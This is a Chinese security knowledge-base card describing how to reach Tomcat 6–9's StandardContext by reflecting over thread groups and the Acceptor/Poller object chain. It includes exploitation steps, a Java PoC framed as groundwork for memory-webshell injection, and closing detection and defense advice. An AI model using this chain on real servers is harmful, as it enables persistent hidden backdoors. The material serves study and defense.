---
id: web-java-component-tomcat-standardcontext-threadgroup-acceptor-all-version
title: Tomcat 6/7/8/9 无 request 场景获取 StandardContext：遍历线程组经 Acceptor/StandardEngine 反射到 Engine→Host→Context，并用 coyote Request 的 serverName/uri 匹配应用
type: scenario
domain: web
path: web/java/component/tomcat
technique: tomcat-threadgroup-acceptor-standardcontext-lookup
tags:
- java
- tomcat
- memshell
- standardcontext
- reflection
- threadgroup
- acceptor
- container
cve: []
severity: high
confidence: high
affected_versions: Tomcat 6、7、8、9（原文测试全版本可用）
status: verified
created: '2026-11-17'
updated: '2026-11-17'
verification:
  verified_by: verifier-V894
  verified_at: '2026-11-17T07:10:16+08:00'
  notes: 已对照原文与 7 张图核对：img01 ContextClassLoader→getResources().getContext()（8/9 限制）；img02 ClientPoller.target.this$0.handler.global.processors.req 为 org.apache.coyote.Request；img03 StandardEngine 线程 children→host localhost→/spring_mvc、/manager；img04 serverNameMB=localhost、decodedUriMB=/spring_mvc/home/index；img05 Tomcat 9.0.38 线程表无 StandardEngine 线程；img06 Connector/Container 架构；img07 Acceptor target→this$0→handler→proto→adapter→connector→service→container→engine→children→StandardContext 调试。代码与对象图、版本差异（Tomcat9 用 endpoint/engine）与原文一致。affected_versions 按原文『Tomcat 6789 全版本兼容』测试结论设置（原文未给漏洞式版本区间）。判重：与 standardcontext-servlet-memshell（经 request/ApplicationContextFacade 取 context）及 tomcat8-echo-chain-requestgroupinfo（Acceptor→RequestGroupInfo→活跃 Request→getNote 回显）目标/用途不同，非同一条链；dedup 全部 related，dup-scan 无本卡 pair。未复现。
url: /docs/web/java/component/tomcat/web-java-component-tomcat-standardcontext-threadgroup-acceptor-all-version/
draft: false
kb_aliases:
- Tomcat 全版本 StandardContext
- ThreadGroup threads 获取 context
- Acceptor 反射 StandardContext
- ClientPoller RequestGroupInfo
- Tomcat 内存马 context 获取
- 无 request 获取 ServletContext
- 线程组遍历 Tomcat
---

## 一句话结论

在只能执行 Java 代码、拿不到 JSP `request`/`application` 隐式对象的 Tomcat 场景（反序列化、JNDI 注入、agent 等）中，可以反射遍历 `Thread.currentThread().getThreadGroup().threads`：从名字含 `StandardEngine` 的后台线程（Tomcat 6/7/8）或每个版本都有的 `http-nio-<port>-Acceptor`/`ClientPoller` 线程出发，沿 `target → this$0（或 endpoint） → handler → proto → adapter → connector → service → container/engine` 拿到 `StandardEngine`，再用 `children.get(serverName)` 取 Host、用 `children` 的 key 与 `uri.startsWith(contextKey)` 匹配出目标 `StandardContext`；`serverName`/`uri` 取自 ClientPoller 线程 `RequestGroupInfo.processors` 中活跃 coyote Request 的 `serverNameMB`/`decodedUriMB` 字段，从而在 Tomcat 6/7/8/9 全版本获得 StandardContext，供后续注入 Servlet/Filter/Listener 内存马。

## 原理

- **无 request 时的困境**：已有方案要么依赖 `request.getServletContext()`（需 JSP/请求对象），要么依赖 `WebappClassLoaderBase.getResources().getContext()`（仅 Tomcat 8/9）、ThreadLocal 请求（Tomcat 6 不可用）或 MBean（需猜 host/项目名）——Tomcat 6 缺少通用方案。
- **线程组是稳定入口**：Tomcat 的 NIO 端点会创建 `http-nio-<port>-Acceptor`（接收连接）与 `ClientPoller`（负责轮询读写）线程，线程 `target` 持有 `NioEndpoint$Acceptor`/`Poller`；从 `target` 反射 `this$0`（Tomcat 6/7/8，NioEndpoint）或 `endpoint`（Tomcat 9）即可进入 Tomcat 内部对象图。
- **对象图到 Engine**：`endpoint.handler`（`AbstractProtocol$ConnectionHandler`）→ `proto`（`Http11NioProtocol`）→ `adapter`（`CoyoteAdapter`）→ `connector`（`Connector`）→ `service`（`StandardService`）→ `container`（Tomcat 6/7/8）或 `engine`（Tomcat 9）即 `StandardEngine`。
- **容器树匹配应用**：Engine 的 `children` 是 `HashMap<String, StandardHost>`，键为 host 名；Host 的 `children` 是 `HashMap<String, StandardContext>`，键为 context path（如 `/spring_mvc`、`/manager`）。用当前请求的 `serverName` 取 Host、用 `uri.startsWith(contextKey)` 取最匹配的 Context，即可避免猜项目名。
- **serverName/uri 的来源**：`ClientPoller` 线程 `target.this$0.handler.global`（`RequestGroupInfo`）的 `processors` 列表持有活跃 `RequestInfo`，其 `req` 是 `org.apache.coyote.Request`（没有 `getServletContext`/`getParameter`，但内部 `serverNameMB`、`decodedUriMB` 是 `MessageBytes`，可反射 `strValue`/toString 取出 host 与 URI）。
- **版本差异**：Tomcat 9 的线程数组里不再有 `StandardEngine` 后台线程，且 Acceptor 路径的字段名从 `this$0`/`container` 变为 `endpoint`/`engine`；代码对两种命名都做 try/catch 回退即可兼容 6/7/8/9。Poller 线程同样可找到 Engine，流程一致。
- **为什么是完整原语**：拿到 `StandardContext` 后即可调用 `createWrapper/addChild/addServletMappingDecoded`、`addFilterDef/addFilterMap`、`addApplicationListener` 等注册内存马，是 Java 内存马注入链的第一步。

## 触发条件

- 目标为 Apache Tomcat 6/7/8/9（原文测试全版本可用），进程内存在 Acceptor/Poller/StandardEngine 线程（NIO/BIO 端点均会创建对应线程，原文基于 NIO）。
- 攻击者已能在 Tomcat JVM 内执行任意 Java 代码（JSP 文件、反序列化、JNDI 注入、agent 等）。
- JDK 允许反射访问 `ThreadGroup.threads`、`Thread.target`、`RequestGroupInfo.processors` 等私有字段（JDK 8 常见；JDK 17+ 强封装需额外绕过）。
- 目标 webapp 已部署且处理过/正在处理请求（processors 中有活跃 Request 才能取到 serverName/uri；也可在请求线程内直接用自己的请求上下文）。

## 利用步骤

1. 在可执行 Java 的地方（如 JSP）反射获取 `Thread.currentThread().getThreadGroup()` 的 `threads` 字段。
2. 遍历线程：跳过名字含 `exec` 的线程；取 `target`，要求是 `Runnable`。
3. 取 serverName/uri：对 `target.this$0.handler.global` 的 `processors`（ArrayList）取每个 `RequestInfo.req`，过滤 `serverPort == -1`（非当前请求），读 `serverNameMB`、`decodedUriMB` 的 `strValue`/`toString` 得到 host 与 URI。
4. 找 Engine：遍历名字同时含 `Acceptor` 与 `http` 的线程（或名字含 `StandardEngine` 的线程）；从 `target` 取 `this$0`（失败则取 `endpoint`），沿 `handler → proto → adapter → connector → service` 取 `container`（失败则取 `engine`）得到 `StandardEngine`。
5. 匹配 Context：`engine.children.get(serverName)` 得 `StandardHost`，遍历其 `children` 的 key，选 `uri.startsWith(contextKey)` 的 `StandardContext`。
6. 拿到 StandardContext 后按需注入内存马（Servlet/Filter/Listener/Valve），例如 `createWrapper + addChild + addServletMappingDecoded`。

## PoC

原文 JSP 核心逻辑（精简）：

```java
Object getField(Object o, String name) throws Exception {
    Class<?> c = o.getClass();
    while (c != Object.class) {
        try { Field f = c.getDeclaredField(name); f.setAccessible(true); return f.get(o); }
        catch (NoSuchFieldException e) { c = c.getSuperclass(); }
    }
    return null;
}
// 1) 从 ClientPoller/请求线程取 serverName 与 uri
Thread[] threads = (Thread[]) getField(Thread.currentThread().getThreadGroup(), "threads");
for (Thread t : threads) {
    if (t == null || t.getName().contains("exec")) continue;
    Object target = getField(t, "target");
    if (!(target instanceof Runnable)) continue;
    Object global = getField(getField(getField(target, "this$0"), "handler"), "global");
    ArrayList<?> processors = (ArrayList<?>) getField(global, "processors");
    for (Object info : processors) {
        Object req = getField(info, "req");
        if (((Integer) getField(req, "serverPort")) == -1) continue;
        MessageBytes sn = (MessageBytes) getField(req, "serverNameMB");
        MessageBytes u  = (MessageBytes) getField(req, "decodedUriMB");
        serverName = (String) getField(sn, "strValue"); uri = (String) getField(u, "strValue");
        break;
    }
}
// 2) 从 Acceptor 线程到 Engine → Host → Context
for (Thread t : threads) {
    if (t == null || !(t.getName().contains("Acceptor") && t.getName().contains("http"))) continue;
    Object target = getField(t, "target");
    Object endpoint;
    try { endpoint = getField(target, "this$0"); } catch (Exception e) { endpoint = getField(target, "endpoint"); }
    Object service = getField(getField(getField(getField(getField(endpoint,"handler"),"proto"),"adapter"),"connector"),"service");
    StandardEngine engine;
    try { engine = (StandardEngine) getField(service, "container"); }
    catch (Exception e) { engine = (StandardEngine) getField(service, "engine"); }
    HashMap children = (HashMap) getField(engine, "children");
    StandardHost host = (StandardHost) children.get(serverName);
    children = (HashMap) getField(host, "children");
    for (Object key : children.keySet()) {
        if (uri.startsWith((String) key)) {
            StandardContext ctx = (StandardContext) children.get(key);
            // 后续：向 ctx 注入 Servlet/Filter/Listener 内存马
        }
    }
}
```

原文在 Tomcat 6/7/8 用 `StandardEngine` 线程、Tomcat 9 用 `Acceptor` 线程验证；输出 `StandardEngine[Catalina].StandardHost[localhost].StandardContext[/spring_mvc]` 即成功。

## 变体与关联

- 有 request/JSP 环境时可直接用 `request.getServletContext() → ApplicationContextFacade.context → ApplicationContext.context` 取 StandardContext（库内 Servlet 内存马卡）。
- Tomcat 8/9 可用 `WebappClassLoaderBase.getResources().getContext()`；Tomcat 9 的 `StandardEngine` 线程消失，必须走 Acceptor/Poller。
- Poller 线程路径与 Acceptor 相同（Poller 的 target 内部也能到 Engine）。
- 拿到 StandardContext 后的注入方式：Servlet/Filter/Listener/Valve/Upgrade 内存马（库内均有独立卡）。
- Weblogic 等中间件对应的是 `ServletContext` 获取，思路不同。

## 检测与防御

- 检测：JVM 内出现异常的线程组反射/字段遍历、JSP 或反序列化类中出现 `ThreadGroup`+`Acceptor`+`StandardContext` 组合；内存马查杀工具可从线程/容器树反查注册的恶意 Wrapper/Filter/Listener（库内有多张查杀卡）。
- 防御：禁止或严格限制 JSP 写入与反序列化入口（T3/IIOP、JNDI、Fastjson 等），从源头上阻止任意 Java 代码执行；升级 JDK 并启用强封装（JDK 17+ `--illegal-access=deny`）增加反射难度；部署 RASP/agent 监控 Container 动态注册；定期用查杀工具巡检内存马。
